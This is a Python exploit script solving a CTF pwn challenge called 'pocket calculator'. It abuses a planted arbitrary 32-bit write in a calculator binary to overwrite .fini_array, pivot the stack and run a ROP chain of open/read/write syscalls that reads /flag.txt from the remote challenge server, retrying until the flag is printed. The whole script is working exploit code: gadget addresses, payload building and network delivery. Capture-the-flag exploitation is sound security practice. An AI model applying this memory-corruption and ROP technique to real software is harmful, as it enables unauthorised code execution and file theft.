#!/usr/bin/env python3
"""
GlacierCTF 2026 - "pocket calculator" (pwn/rev, 120)

Reads /flag.txt on the remote service.

The binary is a static non-PIE x86-64 C++ RPN/ALG calculator whose object heap
("SecureHeap") stores objects in PROT_NONE pages that are decompressed one
instruction at a time via SIGSEGV + single-step.  Operation::apply @0x4070c0 has
a planted arbitrary-32-bit-write: an ALG-mode line

        ADDR + VALUE

with VALUE != 0 and ADDR >= 0x400000 landing in a writable page performs
        *(u32*)ADDR = (u32)VALUE

At exit call_fini @0x4c4be0 sets rbp = 0x5e4320 and calls, in order,
[0x5e4330] (release_registered_frames, left untouched) and then [0x5e4328]
(.fini_array[0]).  Pointing .fini_array[0] at `leave;ret` pivots the stack to
whatever [0x5e4320] holds, giving a full ROP chain.

Reliability rule discovered empirically: a write whose value is smaller than the
previous write's value deterministically crashes the process, so all writes are
emitted sorted by value ascending.  Zero-valued writes are skipped entirely (the
8-byte high dwords of the targets are already zero).
"""
import socket
import sys
import time
import re

# ---- gadgets (static, non-PIE) -------------------------------------------
POP_RAX = 0x447C0A
POP_RDI = 0x402E37
POP_RSI = 0x402B58
POP_RDX = 0x4249D2
SYSCALL = 0x4FD432          # syscall ; ret
LEAVE_RET = 0x4C1087        # leave ; ret

RBP_SLOT = 0x5E4320         # .init_array[11], already consumed at startup
FINI0 = 0x5E4328            # .fini_array[0]

CHAIN = 0x604548            # ROP chain (unused .bss past the SecureHeap tables)
STR = 0x604600
BUF = 0x604700
NLEN = 0x100

HOST = "srv01.glacierctf.com"
PORT = 13373


def build(path=b"/flag.txt"):
    chain = [
        POP_RAX, 2,
        POP_RDI, STR,
        POP_RSI, 0,          # open(path, O_RDONLY, 0) - rsi must be 0
        SYSCALL,             # -> rax = fd (3)
        POP_RAX, 0,
        POP_RDI, 3,
        POP_RSI, BUF,
        POP_RDX, NLEN,
        SYSCALL,             # read
        POP_RAX, 1,
        POP_RDI, 1,
        SYSCALL,             # write(1, BUF, NLEN)
    ]

    writes = []

    def W(addr, val):
        v = val & 0xFFFFFFFF
        if v:
            writes.append((addr & 0xFFFFFFFF, v))

    W(RBP_SLOT, CHAIN - 8)
    W(FINI0, LEAVE_RET)
    for i, v in enumerate(chain):
        W(CHAIN + 8 * i, v)

    blob = path + b"\x00"
    blob += b"\x00" * ((4 - len(blob) % 4) % 4)
    for i in range(0, len(blob), 4):
        W(STR + i, int.from_bytes(blob[i:i + 4], "little"))

    # ascending by value: avoids the "small value after large value" crash
    writes.sort(key=lambda t: t[1])

    lines = ["alg"] + ["%d + %d" % (a, v) for a, v in writes] + ["quit"]
    return ("\n".join(lines) + "\n").encode(), len(writes)


def attempt(payload):
    try:
        s = socket.create_connection((HOST, PORT), timeout=10)
    except Exception as e:
        return None, str(e)
    s.settimeout(8)
    try:
        s.sendall(payload)
    except Exception as e:
        s.close()
        return None, str(e)
    buf = b""
    try:
        while True:
            chunk = s.recv(8192)
            if not chunk:
                break
            buf += chunk
            if b"gctf{" in buf:
                break
    except Exception:
        pass
    s.close()
    return buf, None


def main():
    payload, n = build()
    sys.stderr.write("[*] %d writes, %d payload bytes\n" % (n, len(payload)))
    tries = int(sys.argv[1]) if len(sys.argv) > 1 else 40
    for i in range(1, tries + 1):
        buf, err = attempt(payload)
        if err:
            sys.stderr.write("[%d] %s\n" % (i, err))
            time.sleep(0.3)
            continue
        if b"gctf{" in buf:
            flag = re.search(rb"gctf\{[^}]*\}", buf).group(0).decode()
            open("proof.log", "wb").write(buf)
            print(flag)
            return 0
        # diagnostic: a run that reached the destructor but printed only zeros
        zeros = b"SecureHeap destruction done" in buf and buf.endswith(b"\x00" * 64)
        sys.stderr.write("[%d] miss (bytes=%d%s)\n"
                         % (i, len(buf), ", chain ran but read empty" if zeros else ""))
        time.sleep(0.2)
    sys.stderr.write("gave up after %d attempts\n" % tries)
    return 1


if __name__ == "__main__":
    sys.exit(main())
